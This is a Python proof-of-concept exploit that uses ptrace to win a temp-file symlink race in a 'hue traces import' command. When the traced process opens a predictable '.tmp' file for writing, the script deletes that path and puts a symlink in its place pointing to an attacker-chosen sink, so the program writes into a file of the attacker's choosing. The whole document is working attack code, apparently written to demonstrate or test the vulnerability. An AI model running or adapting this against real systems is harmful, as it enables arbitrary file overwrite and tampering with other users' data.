#!/usr/bin/env python3
"""Win the temp-file race at the open syscall, then let that open run.

`hue traces import` lists the output directory and later opens a predictable
`<name>.tmp` for writing. This tracer stops the child on syscall entry and,
for a write open of one of those names, replaces the path with a symlink to
the caller's sink before the kernel resolves it. That is after any userspace
stat of the same path. The open itself is the process's real open.
"""

import ctypes
import os
import sys

AT_FDCWD = (1 << 64) - 100
O_ACCMODE = 3
O_PATH = 0x200000
O_DIRECTORY = 0x10000
SYS_OPENAT = 257
SYS_OPENAT2 = 437

PTRACE_TRACEME = 0
PTRACE_PEEKDATA = 2
PTRACE_SYSCALL = 24
PTRACE_SETOPTIONS = 0x4200
PTRACE_GETREGS = 12
PTRACE_O_TRACESYSGOOD = 0x1
PTRACE_O_TRACEFORK = 0x2
PTRACE_O_TRACEVFORK = 0x4
PTRACE_O_TRACECLONE = 0x8
PTRACE_O_EXITKILL = 0x100000
OPTIONS = (
    PTRACE_O_TRACESYSGOOD
    | PTRACE_O_TRACEFORK
    | PTRACE_O_TRACEVFORK
    | PTRACE_O_TRACECLONE
    | PTRACE_O_EXITKILL
)


class Regs(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_uint64),
        ("r14", ctypes.c_uint64),
        ("r13", ctypes.c_uint64),
        ("r12", ctypes.c_uint64),
        ("rbp", ctypes.c_uint64),
        ("rbx", ctypes.c_uint64),
        ("r11", ctypes.c_uint64),
        ("r10", ctypes.c_uint64),
        ("r9", ctypes.c_uint64),
        ("r8", ctypes.c_uint64),
        ("rax", ctypes.c_uint64),
        ("rcx", ctypes.c_uint64),
        ("rdx", ctypes.c_uint64),
        ("rsi", ctypes.c_uint64),
        ("rdi", ctypes.c_uint64),
        ("orig_rax", ctypes.c_uint64),
        ("rip", ctypes.c_uint64),
        ("cs", ctypes.c_uint64),
        ("eflags", ctypes.c_uint64),
        ("rsp", ctypes.c_uint64),
        ("ss", ctypes.c_uint64),
        ("fs_base", ctypes.c_uint64),
        ("gs_base", ctypes.c_uint64),
        ("ds", ctypes.c_uint64),
        ("es", ctypes.c_uint64),
        ("fs", ctypes.c_uint64),
        ("gs", ctypes.c_uint64),
    ]


libc = ctypes.CDLL(None, use_errno=True)
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_uint64, ctypes.c_uint64]
libc.ptrace.restype = ctypes.c_uint64


def ptrace(request: int, pid: int, addr: int = 0, data: int = 0) -> int:
    ctypes.set_errno(0)
    result = libc.ptrace(request, pid, addr, data)
    error = ctypes.get_errno()
    if result == 2**64 - 1 and error:
        raise OSError(error, os.strerror(error))
    return result


def read_cstr(pid: int, addr: int) -> str:
    out = bytearray()
    while len(out) < 4096:
        word = ptrace(PTRACE_PEEKDATA, pid, addr & ~7)
        raw = word.to_bytes(8, "little")
        chunk = raw[addr & 7 :]
        if 0 in chunk:
            out += chunk[: chunk.index(0)]
            return out.decode("utf-8", "surrogateescape")
        out += chunk
        addr += len(chunk)
    return out.decode("utf-8", "surrogateescape")


def read_u64(pid: int, addr: int) -> int:
    if addr % 8 == 0:
        return ptrace(PTRACE_PEEKDATA, pid, addr)
    first = ptrace(PTRACE_PEEKDATA, pid, addr & ~7).to_bytes(8, "little")
    second = ptrace(PTRACE_PEEKDATA, pid, (addr & ~7) + 8).to_bytes(8, "little")
    return int.from_bytes((first + second)[addr & 7 : (addr & 7) + 8], "little")


def sink_for(path: str) -> str | None:
    base = os.path.basename(path)
    if base == "manifest.json.tmp":
        return os.environ.get("HUE_ATTACK_SINK_MANIFEST") or None
    if base == "progress.json.tmp":
        return os.environ.get("HUE_ATTACK_SINK_PROGRESS") or None
    if base.endswith(".json.gz.tmp"):
        return os.environ.get("HUE_ATTACK_SINK_BATCH") or None
    if base.endswith(".blob.tmp"):
        return os.environ.get("HUE_ATTACK_SINK_BLOB") or None
    return None


def absolute(pid: int, dirfd: int, path: str) -> str | None:
    if os.path.isabs(path):
        return path
    if dirfd == AT_FDCWD:
        try:
            root = os.readlink(f"/proc/{pid}/cwd")
        except OSError:
            return None
        return os.path.join(root, path)
    try:
        root = os.readlink(f"/proc/{pid}/fd/{dirfd & 0xFFFFFFFF}")
    except OSError:
        return None
    return os.path.join(root, path)


def plant(path: str, sink: str) -> None:
    try:
        os.unlink(path)
    except FileNotFoundError:
        pass
    os.symlink(sink, path)


def on_entry(pid: int, regs: Regs) -> None:
    if regs.orig_rax == SYS_OPENAT:
        dirfd, pointer, flags = regs.rdi, regs.rsi, regs.rdx
    elif regs.orig_rax == SYS_OPENAT2:
        dirfd, pointer, flags = regs.rdi, regs.rsi, read_u64(pid, regs.r10)
    else:
        return
    if flags & O_PATH or flags & O_DIRECTORY or (flags & O_ACCMODE) == 0:
        return
    path = read_cstr(pid, pointer)
    sink = sink_for(path)
    if not sink:
        return
    full = absolute(pid, dirfd, path)
    if full:
        plant(full, sink)


def main() -> int:
    if "--" not in sys.argv:
        print("usage: trace-import-symlink-race.py -- command [args...]", file=sys.stderr)
        return 2
    command = sys.argv[sys.argv.index("--") + 1 :]
    if not command:
        return 2
    root = os.fork()
    if root == 0:
        ptrace(PTRACE_TRACEME, 0)
        os.execvpe(command[0], command, os.environ)
        return 127
    entering: set[int] = set()
    status0 = os.waitpid(root, 0)[1]
    if os.WIFEXITED(status0) or os.WIFSIGNALED(status0):
        return os.waitstatus_to_exitcode(status0)
    ptrace(PTRACE_SETOPTIONS, root, 0, OPTIONS)
    ptrace(PTRACE_SYSCALL, root, 0, 0)
    exit_code = 1
    while True:
        try:
            pid, status = os.waitpid(-1, 0)
        except ChildProcessError:
            return exit_code
        if os.WIFEXITED(status) or os.WIFSIGNALED(status):
            if pid == root:
                exit_code = os.waitstatus_to_exitcode(status)
            continue
        if not os.WIFSTOPPED(status):
            continue
        sig = os.WSTOPSIG(status)
        event = (status >> 16) & 0xFF
        if sig == (5 | 0x80) and event == 0:
            if pid not in entering:
                entering.add(pid)
                regs = Regs()
                ptrace(PTRACE_GETREGS, pid, 0, ctypes.addressof(regs))
                on_entry(pid, regs)
            else:
                entering.discard(pid)
            ptrace(PTRACE_SYSCALL, pid, 0, 0)
            continue
        forwarded = 0 if event or sig in (5, 19) else sig
        ptrace(PTRACE_SYSCALL, pid, 0, forwarded)


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except OSError as error:
        print(f"trace-import-symlink-race: {error}", file=sys.stderr)
        raise SystemExit(1) from error
